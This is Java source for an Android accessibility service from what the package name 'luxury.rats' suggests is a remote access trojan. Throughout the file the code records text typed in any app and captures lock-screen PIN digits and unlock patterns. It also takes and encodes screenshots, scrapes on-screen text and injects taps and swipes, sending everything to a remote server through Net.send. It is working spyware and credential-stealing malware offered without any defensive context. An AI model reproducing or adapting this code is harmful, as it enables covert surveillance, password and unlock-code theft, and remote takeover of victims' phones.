package luxury.rats;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.graphics.Bitmap;
import android.graphics.Path;
import android.view.Display;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.io.ByteArrayOutputStream;
import org.json.JSONObject;

public class LuxAcc extends AccessibilityService {
    public static LuxAcc self;

    @Override public void onServiceConnected() { self = this; }
    @Override public void onInterrupt() {}

    private final StringBuilder pinBuf = new StringBuilder();
    private long lastKey = 0;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        try { keyguard(e); } catch (Exception ex) {}
        try {
            if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                CharSequence t = e.getText() == null ? "" : String.join(" ", e.getText());
                if (t.length() > 0) {
                    JSONObject o = new JSONObject();
                    o.put("type", "key");
                    o.put("pkg", e.getPackageName());
                    o.put("text", t);
                    Net.send(o);
                }
            }
        } catch (Exception ex) {}
    }

    public void snap() {
        takeScreenshot(Display.DEFAULT_DISPLAY, getMainExecutor(), new TakeScreenshotCallback() {
            @Override
            public void onSuccess(ScreenshotResult r) {
                try {
                    Bitmap b = Bitmap.wrapHardwareBuffer(r.getHardwareBuffer(), r.getColorSpace());
                    int w = b.getWidth() / 2, h = b.getHeight() / 2;
                    Bitmap s = Bitmap.createScaledBitmap(b, w, h, true);
                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                    s.compress(Bitmap.CompressFormat.JPEG, 55, bos);
                    JSONObject o = new JSONObject();
                    o.put("type", "screen");
                    o.put("img", android.util.Base64.encodeToString(bos.toByteArray(), android.util.Base64.NO_WRAP));
                    Net.send(o);
                    s.recycle(); b.recycle();
                } catch (Exception e) {}
            }
            @Override public void onFailure(int code) {}
        });
    }

    public void tap(int x, int y) {
        Path p = new Path();
        p.moveTo(x, y);
        GestureDescription.Builder b = new GestureDescription.Builder();
        b.addStroke(new GestureDescription.StrokeDescription(p, 0, 60));
        dispatchGesture(b.build(), null, null);
    }

    public void swipe(int x1, int y1, int x2, int y2, int ms) {
        Path p = new Path();
        p.moveTo(x1, y1);
        p.lineTo(x2, y2);
        GestureDescription.Builder b = new GestureDescription.Builder();
        b.addStroke(new GestureDescription.StrokeDescription(p, 0, Math.max(ms, 80)));
        dispatchGesture(b.build(), null, null);
    }

    public void read() {
        try {
            AccessibilityNodeInfo r = getRootInActiveWindow();
            StringBuilder sb = new StringBuilder();
            walk(r, sb, 0);
            JSONObject o = new JSONObject();
            o.put("type", "reader");
            o.put("text", sb.toString());
            Net.send(o);
        } catch (Exception e) {}
    }

    private void walk(AccessibilityNodeInfo n, StringBuilder sb, int d) {
        if (n == null || d > 40) return;
        CharSequence t = n.getText();
        if (t == null) t = n.getContentDescription();
        if (t != null && t.length() > 0) sb.append(t).append("\n");
        for (int i = 0; i < n.getChildCount(); i++) walk(n.getChild(i), sb, d + 1);
    }

    private void keyguard(AccessibilityEvent e) {
        android.app.KeyguardManager km =
            (android.app.KeyguardManager) getSystemService(KEYGUARD_SERVICE);
        if (km == null || !km.isKeyguardLocked()) return;
        if (!"com.android.systemui".equals(String.valueOf(e.getPackageName()))) return;

        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            AccessibilityNodeInfo n = e.getSource();
            String t = n != null && n.getText() != null ? n.getText().toString() : "";
            String cd = n != null && n.getContentDescription() != null ? n.getContentDescription().toString() : "";
            String cls = n != null && n.getClassName() != null ? n.getClassName().toString() : "";
            send("kgdbg", cls + " | t=" + t + " | d=" + cd);
            if (t.isEmpty() && cd.matches("[0-9]")) t = cd;
            if (t.matches("[0-9]")) {
                if (System.currentTimeMillis() - lastKey > 15000) pinBuf.setLength(0);
                lastKey = System.currentTimeMillis();
                pinBuf.append(t);
                send("pinkey", pinBuf.toString());
            }
        }
        if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            AccessibilityNodeInfo r = getRootInActiveWindow();
            String d = findDesc(r, 0);
            if (d != null) send("pattern", d);
        }
    }

    private String findDesc(AccessibilityNodeInfo n, int depth) {
        if (n == null || depth > 30) return null;
        CharSequence c = n.getContentDescription();
        if (c != null && c.toString().matches("[0-9](,[0-9]){2,}")) return c.toString();
        for (int i = 0; i < n.getChildCount(); i++) {
            String r = findDesc(n.getChild(i), depth + 1);
            if (r != null) return r;
        }
        return null;
    }

    private void send(String type, String v) {
        try {
            JSONObject o = new JSONObject();
            o.put("type", type);
            o.put("v", v);
            Net.send(o);
        } catch (Exception e) {}
    }
}
